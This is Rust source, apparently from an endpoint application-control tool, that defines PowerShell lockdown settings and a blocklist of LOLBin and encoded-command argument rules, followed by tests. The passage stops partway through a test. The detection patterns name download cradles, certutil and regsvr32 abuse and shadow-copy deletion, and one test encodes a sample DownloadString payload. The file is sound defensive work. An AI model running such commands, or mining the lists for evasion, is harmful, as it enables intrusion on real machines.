//! PowerShell language-mode policy, lockdown settings, and versioned built-in
//! managed argument rule pack (#94, #99).

#![forbid(unsafe_code)]

use palisade_core::Uuid7;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};

use crate::model::{
    Action, Criterion, DenyOptions, Effects, EnforcementOverride, Field, Match, Metadata, OnExpire,
    Operator, Os, Rule, RuleId, RuleMetadata, RuleSet, RuleSetId, RuleSetKind,
};

/// Current version of the built-in managed argument rule pack (#99).
pub const BUILTIN_ARGUMENT_PACK_VERSION: &str = "1.0.0";

/// PowerShell language mode policy (`powershell.language_mode`, #94).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum PowerShellLanguageMode {
    /// Do not influence PowerShell language mode.
    Default,
    /// Explicitly ensure `FullLanguage` (warning-level; requires explicit risk acknowledgement).
    Full,
    /// Untrusted scripts and interactive sessions run in Constrained Language Mode (recommended).
    #[default]
    ConstrainedForUntrusted,
    /// Every session enters CLM; only signed or allowlisted scripts receive `FullLanguage`.
    ConstrainedAlways,
}

/// What happens when an untrusted PowerShell script is run (`powershell.on_untrusted_script`, #94).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum UntrustedScriptAction {
    /// Execute in Constrained Language Mode (default).
    #[default]
    RunConstrained,
    /// Block execution outright (maps to `BlockScriptOnPolicyFailure` in OS-native policy).
    Block,
}

/// Policy for interactive PowerShell sessions (`powershell.interactive`, #94).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum InteractivePowerShellPolicy {
    /// Permit interactive sessions.
    Allow,
    /// Permit interactive sessions in Constrained Language Mode (default).
    #[default]
    Constrained,
    /// Deny interactive PowerShell for non-administrators (stricter ISM-1491 posture).
    DenyForNonAdmins,
}

/// Action taken when a non-standard host loads `System.Management.Automation.dll` (#94).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum CustomPsHostAction {
    /// Log a `custom_ps_host` audit event (default).
    #[default]
    Audit,
    /// Block custom PowerShell hosts.
    Block,
}

/// Typed PowerShell lockdown and downgrade-protection settings (#94).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(default, deny_unknown_fields)]
pub struct PowerShellSettings {
    /// Desired language mode posture.
    pub language_mode: PowerShellLanguageMode,
    /// Explicit acknowledgement required when `language_mode == full`.
    #[serde(default, skip_serializing_if = "core::ops::Not::not")]
    pub full_language_risk_acknowledged: bool,
    /// Action on untrusted script files (`run_constrained` or `block`).
    pub on_untrusted_script: UntrustedScriptAction,
    /// Restrict PowerShell entry to `-File` only (requires PS >= 7.6.6 natively; uses #99 argument rules on older versions).
    pub file_only_entry: bool,
    /// Interactive PowerShell session control.
    pub interactive: InteractivePowerShellPolicy,
    /// Deny `__PSScriptPolicyTest_*` probe temp files when enforcing without native policy so PS enters CLM.
    pub signal_lockdown_via_probe: bool,
    /// Legacy fallback setting `__PSLockdownPolicy=4` (weak/admin-reversible; off by default).
    pub legacy_env_lockdown_fallback: bool,
    /// Enable `PowerShellCore/Analytic` event 16387 audit collection in audit mode (PS 7.4+).
    pub collect_clm_analytic_events: bool,
    /// Block `powershell.exe -Version 2` downgrade attempts (ISM-1621).
    pub block_v2_downgrade: bool,
    /// Policy for non-standard hosts loading `System.Management.Automation.dll`.
    pub custom_host: CustomPsHostAction,
}

impl Default for PowerShellSettings {
    fn default() -> Self {
        Self {
            language_mode: PowerShellLanguageMode::ConstrainedForUntrusted,
            full_language_risk_acknowledged: false,
            on_untrusted_script: UntrustedScriptAction::RunConstrained,
            file_only_entry: false,
            interactive: InteractivePowerShellPolicy::Constrained,
            signal_lockdown_via_probe: true,
            legacy_env_lockdown_fallback: false,
            collect_clm_analytic_events: false,
            block_v2_downgrade: true,
            custom_host: CustomPsHostAction::Audit,
        }
    }
}

/// Metadata entry for one built-in managed interpreter argument rule (#99).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
pub struct ManagedArgumentRule {
    /// Stable rule slug (e.g. `ps.encoded_command.non_admin`).
    pub slug: String,
    /// Deterministic rule ID.
    pub rule_id: RuleId,
    /// Pack version this rule belongs to.
    pub version: String,
    /// Human-readable title.
    pub name: String,
    /// MITRE ATT&CK technique IDs (e.g. `T1059.001`).
    pub mitre: Vec<String>,
    /// Whether this rule belongs in a non-overridable mandatory blocklist.
    pub mandatory: bool,
    /// Whether the rule defaults to enforce (`true`) or audit (`false`).
    pub default_enforce: bool,
    /// Documented false-positive guidance for administrators.
    pub false_positive_note: String,
    /// Compiled match tree for evaluation.
    pub match_: Match,
}

const fn stable_uuid(band: u16, n: u32) -> Uuid7 {
    let [b_hi, b_lo] = (band & 0x0fff).to_be_bytes();
    let [n0, n1, n2, n3] = n.to_be_bytes();
    let bytes = [
        0x01,
        0x94,
        0x7a,
        0x10,
        0x00,
        0x00,
        0x70 | b_hi,
        b_lo,
        0x80,
        0x00,
        0x00,
        0x00,
        n0,
        n1,
        n2,
        n3,
    ];
    match Uuid7::from_bytes(bytes) {
        Some(u) => u,
        None => unreachable!(),
    }
}

/// Stable RuleSetId for the built-in managed argument rule pack (#99).
#[must_use]
pub fn builtin_argument_pack_id() -> RuleSetId {
    RuleSetId::from(stable_uuid(0x701, 1))
}

fn crit(field: Field, operator: Operator, values: &[&str]) -> Match {
    Match::Criterion(Criterion::new(field, operator, values.iter().copied()))
}

fn ps_host() -> Match {
    Match::Any(vec![
        crit(
            Field::MetaOriginalFilename,
            Operator::Equals,
            &[
                "PowerShell.EXE",
                "PowerShell_ISE.exe",
                "pwsh.exe",
                "pwsh.dll",
            ],
        ),
        crit(
            Field::PathFileName,
            Operator::Wildcard,
            &[
                "powershell.exe",
                "powershell_ise.exe",
                "pwsh.exe",
                "powers~*.exe",
                "power~*.exe",
                "powe~*.exe",
                "pwsh~*.exe",
            ],
        ),
    ])
}

fn image_match(names: &[&str]) -> Match {
    Match::Any(vec![
        crit(Field::PathFileName, Operator::Equals, names),
        crit(Field::MetaOriginalFilename, Operator::Equals, names),
    ])
}

/// Matches a normalised token/substring across tokenised `process.argv`
/// (quotes stripped, whitespace split) as well as raw `process.command_line`.
fn cmdline_or_argv_contains(needles: &[&str]) -> Match {
    Match::Any(vec![
        crit(Field::ProcessArgv, Operator::Contains, needles),
        crit(Field::ProcessCommandLine, Operator::Contains, needles),
    ])
}

/// Returns the versioned built-in managed interpreter argument rules (#99).
#[must_use]
#[allow(clippy::too_many_lines)]
pub fn builtin_argument_rules() -> Vec<ManagedArgumentRule> {
    let v = BUILTIN_ARGUMENT_PACK_VERSION.to_owned();
    let office_or_browser = crit(
        Field::CreatorFileName,
        Operator::Equals,
        &[
            "winword.exe",
            "excel.exe",
            "powerpnt.exe",
            "outlook.exe",
            "msaccess.exe",
            "mspub.exe",
            "onenote.exe",
            "visio.exe",
            "chrome.exe",
            "msedge.exe",
            "firefox.exe",
            "brave.exe",
        ],
    );

    vec![
        ManagedArgumentRule {
            slug: "ps.v2_downgrade".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 1)),
            version: v.clone(),
            name: "Block PowerShell 2.0 downgrade (-Version 2)".to_owned(),
            mitre: vec!["T1059.001".to_owned(), "T1562.001".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "PowerShell 2.0 lacks CLM and script block logging (ISM-1621); legacy scripts must migrate to PS 5.1/7+.".to_owned(),
            match_: Match::All(vec![
                ps_host(),
                crit(
                    Field::ProcessParam,
                    Operator::Wildcard,
                    &[
                        "Version=2",
                        "Version=2.*",
                        "v=2",
                        "v=2.*",
                        "ve=2",
                        "ve=2.*",
                        "ver=2",
                        "ver=2.*",
                        "vers=2",
                        "vers=2.*",
                        "versi=2",
                        "versi=2.*",
                        "versio=2",
                        "versio=2.*",
                    ],
                ),
            ]),
        },
        ManagedArgumentRule {
            slug: "ps.encoded_command.non_admin".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 2)),
            version: v.clone(),
            name: "Block PowerShell -EncodedCommand for non-admins".to_owned(),
            mitre: vec!["T1059.001".to_owned(), "T1027".to_owned()],
            mandatory: false,
            default_enforce: true,
            false_positive_note: "Some RMM and management agents use -EncodedCommand under SYSTEM/admin tokens; scoped to non-admins.".to_owned(),
            match_: Match::All(vec![
                ps_host(),
                crit(
                    Field::ProcessParam,
                    Operator::Equals,
                    &[
                        "EncodedCommand",
                        "e",
                        "ec",
                        "en",
                        "enc",
                        "enco",
                        "encod",
                        "encode",
                        "encoded",
                        "encodedc",
                        "encodedco",
                        "encodedcom",
                        "encodedcomm",
                        "encodedcomma",
                        "encodedcomman",
                    ],
                ),
                crit(Field::UserIsAdmin, Operator::IsFalse, &[]),
            ]),
        },
        ManagedArgumentRule {
            slug: "ps.hidden_noprofile_network".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 3)),
            version: v.clone(),
            name: "Audit hidden NoProfile PowerShell with network indicators".to_owned(),
            mitre: vec!["T1059.001".to_owned(), "T1105".to_owned()],
            mandatory: false,
            default_enforce: false,
            false_positive_note: "Defaults to audit; legitimate update checks may invoke Invoke-WebRequest hidden.".to_owned(),
            match_: Match::All(vec![
                ps_host(),
                crit(
                    Field::ProcessParam,
                    Operator::Equals,
                    &["NoProfile", "nop", "nopr", "nopro", "noprof", "noprofi", "noprofil"],
                ),
                crit(
                    Field::ProcessParam,
                    Operator::Equals,
                    &[
                        "WindowStyle=Hidden",
                        "WindowStyle=1",
                        "w=Hidden",
                        "w=1",
                        "wi=Hidden",
                        "wi=1",
                        "win=Hidden",
                        "win=1",
                        "wind=Hidden",
                        "wind=1",
                        "windo=Hidden",
                        "windo=1",
                        "window=Hidden",
                        "window=1",
                        "windows=Hidden",
                        "windows=1",
                        "windowst=Hidden",
                        "windowst=1",
                        "windowsty=Hidden",
                        "windowsty=1",
                        "windowstyl=Hidden",
                        "windowstyl=1",
                    ],
                ),
                Match::Any(vec![
                    crit(
                        Field::ProcessArgv,
                        Operator::Contains,
                        &["DownloadString", "Invoke-WebRequest", "Net.WebClient", "http://", "https://"],
                    ),
                    crit(Field::ProcessArgv, Operator::Equals, &["iwr"]),
                    crit(
                        Field::ProcessCommandLine,
                        Operator::Contains,
                        &["DownloadString", "Invoke-WebRequest", "iwr ", "Net.WebClient", "http://", "https://"],
                    ),
                    crit(
                        Field::ProcessDecodedCmdline,
                        Operator::Contains,
                        &["DownloadString", "Invoke-WebRequest", "Net.WebClient", "http://", "https://"],
                    ),
                ]),
            ]),
        },
        ManagedArgumentRule {
            slug: "ps.exec_policy_bypass_from_content_handler".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 4)),
            version: v.clone(),
            name: "Block PowerShell ExecutionPolicy Bypass from office or browser".to_owned(),
            mitre: vec!["T1059.001".to_owned(), "T1204".to_owned()],
            mandatory: false,
            default_enforce: true,
            false_positive_note: "Office-suite apps and browsers should never spawn PowerShell with ExecutionPolicy Bypass/Unrestricted.".to_owned(),
            match_: Match::All(vec![
                ps_host(),
                crit(
                    Field::ProcessParam,
                    Operator::Equals,
                    &[
                        "ExecutionPolicy=Bypass",
                        "ExecutionPolicy=Unrestricted",
                        "ep=Bypass",
                        "ep=Unrestricted",
                        "ex=Bypass",
                        "ex=Unrestricted",
                        "exe=Bypass",
                        "exe=Unrestricted",
                        "exec=Bypass",
                        "exec=Unrestricted",
                    ],
                ),
                office_or_browser.clone(),
            ]),
        },
        ManagedArgumentRule {
            slug: "cmd.chain_script_host_from_content_handler".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 5)),
            version: v.clone(),
            name: "Block cmd /c invoking script host from office or browser".to_owned(),
            mitre: vec!["T1059.003".to_owned()],
            mandatory: false,
            default_enforce: true,
            false_positive_note: "Targets cmd /c chaining into powershell, mshta, or certutil from office/browser parents.".to_owned(),
            match_: Match::All(vec![
                image_match(&["cmd.exe"]),
                cmdline_or_argv_contains(&[
                    "powershell",
                    "pwsh",
                    "powers~",
                    "pwsh~",
                    "mshta",
                    "certutil",
                ]),
                office_or_browser,
            ]),
        },
        ManagedArgumentRule {
            slug: "wsh.engine_override".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 6)),
            version: v.clone(),
            name: "Block WSH //E: engine override".to_owned(),
            mitre: vec!["T1059.005".to_owned(), "T1059.007".to_owned()],
            mandatory: false,
            default_enforce: true,
            false_positive_note: "Stops executing arbitrary extensions (.txt) as JScript/VBScript via cscript/wscript //E:.".to_owned(),
            match_: Match::All(vec![
                image_match(&["wscript.exe", "cscript.exe"]),
                crit(Field::ProcessParam, Operator::StartsWith, &["E="]),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.certutil_download_decode".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 7)),
            version: v.clone(),
            name: "Block certutil remote download or decode".to_owned(),
            mitre: vec!["T1105".to_owned(), "T1140".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "Legitimate PKI admins rarely pass -urlcache/-verifyctl/-decode on workstations.".to_owned(),
            match_: Match::All(vec![
                image_match(&["certutil.exe"]),
                crit(
                    Field::ProcessParam,
                    Operator::Equals,
                    &["urlcache", "verifyctl", "decode", "decodehex"],
                ),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.bits_transfer".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 8)),
            version: v.clone(),
            name: "Block BITS CLI download (/transfer, /addfile)".to_owned(),
            mitre: vec!["T1197".to_owned(), "T1105".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "BITS CLI is deprecated; use signed updaters or PowerShell BITS cmdlets.".to_owned(),
            match_: Match::All(vec![
                image_match(&["bitsadmin.exe"]),
                crit(Field::ProcessParam, Operator::Equals, &["transfer", "addfile"]),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.regsvr32_scriptlet".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 9)),
            version: v.clone(),
            name: "Block regsvr32 remote scriptlet (/i:http scrobj.dll)".to_owned(),
            mitre: vec!["T1218.010".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "Remote COM scriptlets loaded via regsvr32 /i:http* are virtually never legitimate.".to_owned(),
            match_: Match::All(vec![
                image_match(&["regsvr32.exe"]),
                Match::Any(vec![
                    crit(
                        Field::ProcessParam,
                        Operator::StartsWith,
                        &["i=http://", "i=https://", "i=ftp://"],
                    ),
                    crit(
                        Field::ProcessArgv,
                        Operator::Contains,
                        &["/i:http", "-i:http", "scrobj.dll"],
                    ),
                    crit(
                        Field::ProcessCommandLine,
                        Operator::Contains,
                        &["/i:http", "-i:http", "scrobj.dll"],
                    ),
                ]),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.rundll32_proxy".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 10)),
            version: v.clone(),
            name: "Block rundll32 script and URL proxy entry points".to_owned(),
            mitre: vec!["T1218.011".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "Blocks javascript:, url.dll,FileProtocolHandler, advpack.dll,LaunchINFSection, zipfldr.dll,RouteTheCall, pcwutl.dll,LaunchApplication.".to_owned(),
            match_: Match::All(vec![
                image_match(&["rundll32.exe"]),
                cmdline_or_argv_contains(&[
                    "javascript:",
                    "FileProtocolHandler",
                    "LaunchINFSection",
                    "RouteTheCall",
                    "LaunchApplication",
                ]),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.wmic_exec_or_xsl".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 11)),
            version: v.clone(),
            name: "Block wmic process call create and remote /format XSL".to_owned(),
            mitre: vec!["T1047".to_owned(), "T1220".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "Blocks WMIC process creation and remote XSL script execution.".to_owned(),
            match_: Match::All(vec![
                image_match(&["wmic.exe"]),
                Match::Any(vec![
                    Match::All(vec![
                        crit(Field::ProcessArgv, Operator::Equals, &["process"]),
                        crit(Field::ProcessArgv, Operator::Equals, &["call"]),
                        crit(Field::ProcessArgv, Operator::Equals, &["create"]),
                    ]),
                    crit(
                        Field::ProcessParam,
                        Operator::StartsWith,
                        &["format=http://", "format=https://", "format=ftp://"],
                    ),
                    crit(
                        Field::ProcessArgv,
                        Operator::Contains,
                        &["/format:http", "-format:http"],
                    ),
                    crit(
                        Field::ProcessCommandLine,
                        Operator::Contains,
                        &["process call create", "/format:http", "-format:http"],
                    ),
                ]),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.forfiles_exec".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 12)),
            version: v.clone(),
            name: "Block forfiles /c proxy execution".to_owned(),
            mitre: vec!["T1202".to_owned()],
            mandatory: false,
            default_enforce: false,
            false_positive_note: "Audit by default; legacy log-cleanup batch jobs occasionally use forfiles /c.".to_owned(),
            match_: Match::All(vec![
                image_match(&["forfiles.exe"]),
                crit(Field::ProcessParam, Operator::Equals, &["c"]),
            ]),
        },
        ManagedArgumentRule {
            slug: "lolbin.tamper_boot_shadow_filter".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 13)),
            version: v.clone(),
            name: "Block bcdedit integrity disable, shadow/backup deletion, and fltmc unload".to_owned(),
            mitre: vec!["T1490".to_owned(), "T1562.001".to_owned()],
            mandatory: true,
            default_enforce: true,
            false_positive_note: "Blocks ransomware shadow-copy deletion, test-signing tampering, and minifilter unload.".to_owned(),
            match_: Match::Any(vec![
                Match::All(vec![
                    image_match(&["bcdedit.exe"]),
                    cmdline_or_argv_contains(&["testsigning", "nointegritychecks"]),
                ]),
                Match::All(vec![
                    image_match(&["vssadmin.exe", "wbadmin.exe"]),
                    Match::Any(vec![
                        Match::All(vec![
                            crit(Field::ProcessArgv, Operator::Equals, &["delete"]),
                            crit(Field::ProcessArgv, Operator::Equals, &["shadows", "catalog"]),
                        ]),
                        crit(
                            Field::ProcessCommandLine,
                            Operator::Contains,
                            &["delete shadows", "delete catalog"],
                        ),
                    ]),
                ]),
                Match::All(vec![
                    image_match(&["fltmc.exe"]),
                    cmdline_or_argv_contains(&["unload"]),
                ]),
                Match::All(vec![
                    image_match(&["mavinject.exe"]),
                    Match::Any(vec![
                        crit(Field::ProcessParam, Operator::Equals, &["injectrunning"]),
                        crit(Field::ProcessArgv, Operator::Contains, &["injectrunning"]),
                        crit(
                            Field::ProcessCommandLine,
                            Operator::Contains,
                            &["injectrunning"],
                        ),
                    ]),
                ]),
                Match::All(vec![
                    image_match(&["odbcconf.exe"]),
                    cmdline_or_argv_contains(&["regsvr"]),
                ]),
            ]),
        },
        ManagedArgumentRule {
            slug: "clickfix.explorer_run_dialog".to_owned(),
            rule_id: RuleId::from(stable_uuid(0x710, 14)),
            version: v,
            name: "ClickFix: explorer spawning shell/script host with network or obfuscation".to_owned(),
            mitre: vec!["T1204.001".to_owned(), "T1059".to_owned()],
            mandatory: false,
            default_enforce: false,
            false_positive_note: "Audit by default, recommended block; catches clipboard-pasted Run-dialog attacks.".to_owned(),
            match_: Match::All(vec![
                crit(Field::CreatorFileName, Operator::Equals, &["explorer.exe"]),
                Match::Any(vec![
                    ps_host(),
                    image_match(&["cmd.exe", "mshta.exe", "curl.exe", "conhost.exe"]),
                ]),
                Match::Any(vec![
                    crit(Field::ProcessParam, Operator::Equals, &["EncodedCommand"]),
                    crit(
                        Field::ProcessArgv,
                        Operator::Contains,
                        &["--headless", "http://", "https://", "iex", "DownloadString"],
                    ),
                    crit(
                        Field::ProcessCommandLine,
                        Operator::Contains,
                        &["--headless", "http://", "https://", "iex", "DownloadString"],
                    ),
                ]),
            ]),
        },
    ]
}

/// Compiles [`builtin_argument_rules`] into a read-only [`RuleSet`] ready for evaluation (#99).
#[must_use]
pub fn builtin_argument_rule_set() -> RuleSet {
    let rules = builtin_argument_rules()
        .into_iter()
        .map(|entry| {
            let mut meta = Metadata {
                comment: Some(entry.false_positive_note),
                tags: entry.mitre,
                ..Metadata::default()
            };
            meta.tags.push(format!("arg_rule:{}", entry.slug));
            Rule {
                id: entry.rule_id,
                display_id: None,
                name: entry.name,
                description: None,
                enabled: true,
                activates_at: None,
                expires_at: None,
                on_expire: OnExpire::default(),
                object_types: Vec::new(),
                match_: entry.match_,
                catch_all: false,
                attribute: false,
                action: Action::Deny(DenyOptions::default()),
                effects: Effects::default(),
                order: None,
                priority: None,
                enforcement_override: if entry.default_enforce {
                    EnforcementOverride::Inherit
                } else {
                    EnforcementOverride::NeverEnforce
                },
                scope: None,
                metadata: RuleMetadata::from(meta),
            }
        })
        .collect();

    RuleSet {
        id: builtin_argument_pack_id(),
        name: "palisade.builtin.arguments".to_owned(),
        description: Some("Built-in managed interpreter argument rules (#99).".to_owned()),
        version: Some(BUILTIN_ARGUMENT_PACK_VERSION.to_owned()),
        kind: RuleSetKind::Blocklist,
        mandatory: false,
        os: Os::Windows,
        read_only: true,
        hidden: false,
        mode_override: None,
        allow_child_suppress: Some(false),
        category_path: Some("Scripts/Arguments".to_owned()),
        band: 0,
        rules,
        metadata: Metadata::default(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::context::{EvaluationContext, ProcessContext};
    use crate::evaluate::{Evaluator, Subject};
    use crate::facts::{ObjectFacts, PathFact, PathVariables};
    use crate::model::{
        Mode, ObjectType, Policy, PolicyDocument, PolicyId, PolicySettings, PrecedenceModel,
    };
    use crate::schema;
    use palisade_core::path::VolumeMap;

    #[test]
    fn builtin_argument_rule_set_validates_cleanly() {
        let rs = builtin_argument_rule_set();
        let doc = PolicyDocument {
            schema_version: schema::CURRENT,
            policy: Policy {
                id: PolicyId::from(stable_uuid(0x700, 1)),
                name: "Arg pack validation".to_owned(),
                description: None,
                revision: 1,
                precedence_model: PrecedenceModel::DenyWins,
                precedence_options: Default::default(),
                mode: Mode::Enforce,
                mode_options: Default::default(),
                settings: PolicySettings::default(),
                unknown: Default::default(),
                governance: Default::default(),
                perf: Default::default(),
                exclusions: Default::default(),
                rule_sets: vec![rs.id],
                scope: None,
                rule_set_scopes: Vec::new(),
                location_profiles: Vec::new(),
                confirm_permit_all: None,
                metadata: Metadata::default(),
            },
            rule_sets: vec![rs],
        };
        assert!(doc.validate().is_ok());
    }

    #[test]
    fn powershell_encoded_and_v2_and_decoded_criteria_evaluate_end_to_end() {
        use base64::Engine as _;
        let payload = "(New-Object Net.WebClient).DownloadString('http://127.0.0.1/x')";
        let utf16: Vec<u8> = payload.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16);

        let rs = builtin_argument_rule_set();
        let doc = PolicyDocument {
            schema_version: schema::CURRENT,
            policy: Policy {
                id: PolicyId::from(stable_uuid(0x700, 2)),
                name: "PS Arg Test".to_owned(),
                description: None,
                revision: 1,
                precedence_model: PrecedenceModel::DenyWins,
                precedence_options: Default::default(),
                mode: Mode::Enforce,
                mode_options: Default::default(),
                settings: PolicySettings::default(),
                unknown: Default::default(),
                governance: Default::default(),
                perf: Default::default(),
                exclusions: Default::default(),
                rule_sets: vec![rs.id],
                scope: None,
                rule_set_scopes: Vec::new(),
                location_profiles: Vec::new(),
                confirm_permit_all: None,
                metadata: Metadata::default(),
            },
            rule_sets: vec![rs],
        }
        .validate()
        .expect("valid policy");
        let eval = Evaluator::new(&doc).expect("compiles");
        let vars = PathVariables::new();
        let facts = ObjectFacts::new()
            .with(Field::MetaOriginalFilename, "PowerShell.EXE")
            .with_path(PathFact::new(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                &VolumeMap::default(),
            ));

        // All four #99 acceptance variants match EncodedCommand rule for non-admins.
        for cmd in [
            format!("powershell -eNc {b64}"),
            format!("powershell \u{2013}enc {b64}"),
            format!("powershell /e {b64}"),
            format!("pwsh -EncodedCommand {b64}"),
        ] {
            let mut ctx = EvaluationContext::new();
            ctx.user.is_admin = Some(false);
            ctx.process = ProcessContext::with_command_line(&cmd);
            assert_eq!(
                ctx.process.decoded_command_line.as_deref(),
                Some(payload),
                "decoded mismatch for {cmd}"
            );
            let d = eval.evaluate(
                &Subject {
                    object_type: ObjectType::Executable,
                    facts: &facts,
                    variables: &vars,
                    context: &ctx,
                },
                crate::decision::TraceId([0; 16]),
            );
            assert!(d.outcome().stops(), "expected block for `{cmd}` -> {d:?}");
        }

        // PowerShell -v 2 blocked even for admins.
        let mut admin_v2 = EvaluationContext::new();
        admin_v2.user.is_admin = Some(true);
        admin_v2.process = ProcessContext::with_command_line("powershell.exe -v 2 -c whoami");
        let d = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &facts,
                variables: &vars,
                context: &admin_v2,
            },
            crate::decision::TraceId([0; 16]),
        );
        assert!(d.outcome().stops());
    }

    #[test]
    fn powershell_83_short_name_and_renamed_original_filename_cannot_bypass_rules() {
        use base64::Engine as _;
        let payload = "Write-Host 'test'";
        let utf16: Vec<u8> = payload.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16);

        let rs = builtin_argument_rule_set();
        let doc = PolicyDocument {
            schema_version: schema::CURRENT,
            policy: Policy {
                id: PolicyId::from(stable_uuid(0x700, 3)),
                name: "PS Short Name & Renamed Test".to_owned(),
                description: None,
                revision: 1,
                precedence_model: PrecedenceModel::DenyWins,
                precedence_options: Default::default(),
                mode: Mode::Enforce,
                mode_options: Default::default(),
                settings: PolicySettings::default(),
                unknown: Default::default(),
                governance: Default::default(),
                perf: Default::default(),
                exclusions: Default::default(),
                rule_sets: vec![rs.id],
                scope: None,
                rule_set_scopes: Vec::new(),
                location_profiles: Vec::new(),
                confirm_permit_all: None,
                metadata: Metadata::default(),
            },
            rule_sets: vec![rs],
        }
        .validate()
        .expect("valid policy");
        let eval = Evaluator::new(&doc).expect("compiles");
        let vars = PathVariables::new();

        // 1. 8.3 short name `POWERS~1.EXE` with `-v 2` (even without MetaOriginalFilename).
        let short_ps_facts = ObjectFacts::new().with_path(PathFact::new(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\POWERS~1.EXE",
            &VolumeMap::default(),
        ));
        let mut ctx_short_v2 = EvaluationContext::new();
        ctx_short_v2.user.is_admin = Some(true);
        ctx_short_v2.process = ProcessContext::with_command_line("POWERS~1.EXE -v 2 -c whoami");
        let d = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &short_ps_facts,
                variables: &vars,
                context: &ctx_short_v2,
            },
            crate::decision::TraceId([0; 16]),
        );
        assert!(d.outcome().stops(), "POWERS~1.EXE -v 2 must be blocked");

        // 2. 8.3 short name `PWSH~1.EXE` with `-eNc` for non-admin.
        let short_pwsh_facts = ObjectFacts::new().with_path(PathFact::new(
            r"C:\Program Files\PowerShell\7\PWSH~1.EXE",
            &VolumeMap::default(),
        ));
        let mut ctx_short_enc = EvaluationContext::new();
        ctx_short_enc.user.is_admin = Some(false);
        ctx_short_enc.process = ProcessContext::with_command_line(format!("PWSH~1.EXE -eNc {b64}"));
        assert_eq!(
            ctx_short_enc.process.decoded_command_line.as_deref(),
            Some(payload)
        );
        let d = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &short_pwsh_facts,
                variables: &vars,
                context: &ctx_short_enc,
            },
            crate::decision::TraceId([0; 16]),
        );
        assert!(d.outcome().stops(), "PWSH~1.EXE -eNc must be blocked");

        // 3. Renamed binary matched via MetaOriginalFilename (`PowerShell.EXE` and `pwsh.dll`),
        //    both with and without `image_hint`.
        let renamed_ps_facts = ObjectFacts::new()
            .with(Field::MetaOriginalFilename, "PowerShell.EXE")
            .with_path(PathFact::new(r"C:\Temp\mytool.exe", &VolumeMap::default()));
        for ctx_proc in [
            ProcessContext::with_command_line_for_image(
                r"C:\Temp\mytool.exe -v 2 -c whoami",
                Some("PowerShell.EXE"),
            ),
            ProcessContext::with_command_line(r"C:\Temp\mytool.exe -ver 2.0 -c whoami"),
        ] {
            let mut ctx = EvaluationContext::new();
            ctx.user.is_admin = Some(true);
            ctx.process = ctx_proc;
            let d = eval.evaluate(
                &Subject {
                    object_type: ObjectType::Executable,
                    facts: &renamed_ps_facts,
                    variables: &vars,
                    context: &ctx,
                },
                crate::decision::TraceId([0; 16]),
            );
            assert!(
                d.outcome().stops(),
                "renamed powershell -v 2 must be blocked"
            );
        }

        let renamed_pwsh_facts = ObjectFacts::new()
            .with(Field::MetaOriginalFilename, "pwsh.dll")
            .with_path(PathFact::new(r"C:\Temp\mytool.exe", &VolumeMap::default()));
        for ctx_proc in [
            ProcessContext::with_command_line_for_image(
                format!(r"C:\Temp\mytool.exe -eNc {b64}"),
                Some("pwsh.dll"),
            ),
            ProcessContext::with_command_line(format!("C:\\Temp\\mytool.exe \u{2013}ec {b64}")),
        ] {
            let mut ctx = EvaluationContext::new();
            ctx.user.is_admin = Some(false);
            ctx.process = ctx_proc;
            let d = eval.evaluate(
                &Subject {
                    object_type: ObjectType::Executable,
                    facts: &renamed_pwsh_facts,
                    variables: &vars,
                    context: &ctx,
                },
                crate::decision::TraceId([0; 16]),
            );
            assert!(d.outcome().stops(), "renamed pwsh -enc must be blocked");
        }
    }

    #[test]
    fn lolbin_rules_resist_whitespace_quote_and_unicode_dash_obfuscation() {
        let rs = builtin_argument_rule_set();
        let doc = PolicyDocument {
            schema_version: schema::CURRENT,
            policy: Policy {
                id: PolicyId::from(stable_uuid(0x700, 4)),
